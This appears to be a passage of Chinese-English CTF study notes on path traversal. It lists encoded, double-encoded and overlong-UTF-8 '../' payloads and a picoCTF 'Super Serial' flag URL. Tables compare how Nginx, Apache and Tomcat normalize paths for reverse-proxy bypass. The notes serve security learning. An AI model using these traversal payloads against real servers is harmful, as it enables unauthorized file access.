## 進入正題
### Request variations
Encoding and double encoding:

- `%2e%2e%2f` 表示 `../`
- `%2e%2e/` 表示 `../`
- `..%2f` 表示 `../` 
- `%2e%2e%5c` 表示 `..\`
- `%2e%2e\` 表示 `..\` 
- `..%5c` 表示 `..\` 
- `%252e%252e%255c` 表示 `..\`
- `..%255c` 表示 `..\`

Percent encoding (aka URL encoding)
Note that web containers perform one level of decoding on percent encoded values from forms and URLs.

..%c0%af represents ../ 
..%c1%9c represents ..\ 
### 實例分析: Super Serial

Flag 在這:
```
http://mercury.picoctf.net:port/%2e%2e%2f/flag
```


## Reverse Proxy Server Bypass

### Reverse Proxy 用途

![](https://i.imgur.com/dpOwXv8.png)

- Load Balancing
- Security Protection
- Rewrite HTTP Res/Req

### Common reverse proxy

- Nginx
- HAProxy
- Varnish HTTP Cache
- Tr(ae)fik
- Apache
- Squid
- Pound

### URL Passing

- Nginx

| Input                   | Normalized |
| ----------------------- | ---------- |
| /path/\.\.                | /          |
| //                      | /          |
| /res/flag1/\.\.//\.\./flag2 | /flag2     |
| /PATH/\.\.;/            | /PATH/\.\.;/ |

- Apache

| Input                       | Normalized |
| --------------------------- | ---------- |
| /path/\.\.                  | /          |
| //                          | //         |
| /res/flag1/\.\.//\.\./flag2 | /res/flag2 |
| /PATH/\.\.;/                | /PATH/\.\.;/ |

- Tomcat


| Input                       | Normalized                      |
| --------------------------- | ------------------------------- |
| /path/\.\.                  | /                               |
| //                          | /                               |
| /res/flag1/\.\.//\.\./flag2 | /flag2                          |
| /PATH/\.\.;/                | /PATH (support path parameters) |

## Reference

- [owasp](https://owasp.org/www-community/attacks/Path_Traversal)
- [AIS3 2021](#)